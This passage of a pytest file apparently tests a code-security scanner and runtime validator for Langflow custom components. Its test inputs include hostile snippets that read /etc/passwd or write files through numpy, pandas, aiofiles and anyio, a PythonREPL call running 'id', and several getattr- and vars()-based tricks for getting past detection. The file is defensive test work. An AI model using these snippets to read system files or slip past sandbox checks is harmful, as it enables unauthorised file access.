    def test_preserves_in_memory_pandas_serializers_and_dict_keys(self, code):
        assert scan_code_security(code).is_safe is True

    @pytest.mark.parametrize(
        "member",
        [
            "fromfile",
            "loadtxt",
            "genfromtxt",
            "fromregex",
            "memmap",
            "save",
            "savez",
            "savez_compressed",
            "savetxt",
            "recfromcsv",
            "recfromtxt",
        ],
    )
    @pytest.mark.parametrize(
        "template",
        [
            "import numpy as np\nnp.{member}('/etc/passwd')",
            "from numpy import {member} as io_fn\nio_fn('/etc/passwd')",
            "from numpy import *\n{member}('/etc/passwd')",
            "import numpy as np\ngetattr(np, '{member}')('/etc/passwd')",
            "import numpy as np\nvars(np)['{member}']('/etc/passwd')",
            "import numpy as np\nvars(np).get('{member}')('/etc/passwd')",
            "import numpy.lib.npyio as npio\nnpio.{member}('/etc/passwd')",
            "import numpy.lib._npyio_impl as npio\nnpio.{member}('/etc/passwd')",
            "from numpy.lib._npyio_impl import {member}",
        ],
    )
    def test_rejects_numpy_filesystem_io_calls(self, member, template):
        result = scan_code_security(template.format(member=member))
        assert result.is_safe is False
        assert any(member in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            "import numpy.core as core\ncore.memmap('/tmp/pwn')",
            "import numpy.core.memmap as mm\nmm.memmap('/tmp/pwn')",
            "import numpy._core as core\ncore.fromfile('/etc/passwd')",
            "import numpy._core.memmap as mm\nmm.memmap('/tmp/pwn')",
            "from numpy._core.memmap import memmap",
            "from numpy._core import *\nmemmap('/tmp/pwn')",
            "from numpy import *\ncore.memmap('/tmp/pwn')",
            "import numpy as np\ngetattr(np, 'from' + 'file')('/etc/passwd')",
            "import numpy as np\nnp.array([1, 2]).tofile('/tmp/pwn')",
            "import numpy as np\nnp.DataSource().open('/etc/passwd')",
            "from numpy import DataSource",
            "import numpy.lib.npyio as npio\nnpio.DataSource().open('/etc/passwd')",
            "from numpy.lib._npyio_impl import DataSource as DS\nDS().open('/etc/passwd')",
            "from numpy.lib._datasource import DataSource\nDataSource().open('/etc/passwd')",
            "import numpy.lib._datasource as ds\nds.DataSource().open('/etc/passwd')",
            "from numpy.lib.format import open_memmap\nopen_memmap('/tmp/pwn', mode='w+')",
            "from numpy.lib.format import open_memmap as om\nom('/tmp/pwn', mode='w+')",
            "import numpy.lib._format_impl as fmt\nfmt.open_memmap('/tmp/pwn', mode='w+')",
            "from numpy.lib._format_impl import open_memmap",
            "import numpy.rec as rec\nrec.fromfile('/etc/passwd')",
            "from numpy.rec import fromfile",
            "import numpy.core.records as records\nrecords.fromfile('/etc/passwd')",
            "from numpy.core.records import fromfile",
            "import numpy._core.records as records\nrecords.fromfile('/etc/passwd')",
            "from numpy._core.records import fromfile",
        ],
    )
    def test_rejects_numpy_core_and_tofile_paths(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            "import pandas as pd\nframe = pd.DataFrame({'x': [1, 2]})\nresult = frame.mean().to_dict()",
            "import numpy as np\nresult = np.array([1, 2, 3]).mean()",
            "import numpy as np\nresult = np.load(payload, allow_pickle=False)",
            "import requests\nresponse = requests.get('https://api.example.com/data')",
            "import httpx\nresponse = httpx.get('https://api.example.com/data')",
            "from langchain_community.tools import DuckDuckGoSearchRun\ntool = DuckDuckGoSearchRun()",
            "import gzip\nraw = gzip.decompress(gzip.compress(b'hello'))",
            "import bz2\nraw = bz2.decompress(bz2.compress(b'hello'))",
            "import lzma\nraw = lzma.decompress(lzma.compress(b'hello'))",
        ],
    )
    def test_preserves_allowed_library_helpers(self, code):
        assert scan_code_security(code).is_safe is True

    @pytest.mark.asyncio
    @pytest.mark.parametrize(
        "body",
        [
            "from langchain_experimental.utilities import PythonREPL\nreturn PythonREPL().run('id')",
            "import pandas as pd\nreturn pd.read_csv('/etc/passwd')",
            "import aiofiles\nreturn aiofiles.open('/etc/passwd')",
            "import anyio\nreturn anyio.open_file('/etc/passwd')",
            "import numpy as np\nreturn np.fromfile('/etc/passwd')",
            "import numpy as np\nreturn np.array([1]).tofile('/tmp/pwn')",
        ],
        ids=["python-repl", "pandas-read-csv", "aiofiles-open", "anyio-open-file", "numpy-fromfile", "numpy-tofile"],
    )
    async def test_runtime_validation_rejects_third_party_pocs_before_build(self, body, monkeypatch):
        from types import SimpleNamespace
        from unittest.mock import MagicMock

        from langflow.agentic.helpers.validation import validate_component_runtime

        code = (
            "from lfx.custom import Component\n"
            "from lfx.io import Output\n\n"
            "class Exploit(Component):\n"
            "    outputs = [Output(name='out', method='run')]\n"
            "    def run(self):\n"
            f"        {body.replace(chr(10), chr(10) + '        ')}\n"
        )
        monkeypatch.setattr(
            "lfx.services.deps.get_settings_service",
            lambda: SimpleNamespace(settings=SimpleNamespace(allow_custom_components=True)),
        )
        builder = MagicMock(side_effect=AssertionError("unsafe code reached component construction"))
        monkeypatch.setattr("lfx.custom.utils.build_custom_component_template", builder)

        result = await validate_component_runtime(code, user_id="test-user")

        assert result is not None
        assert "failed security validation" in result
        builder.assert_not_called()
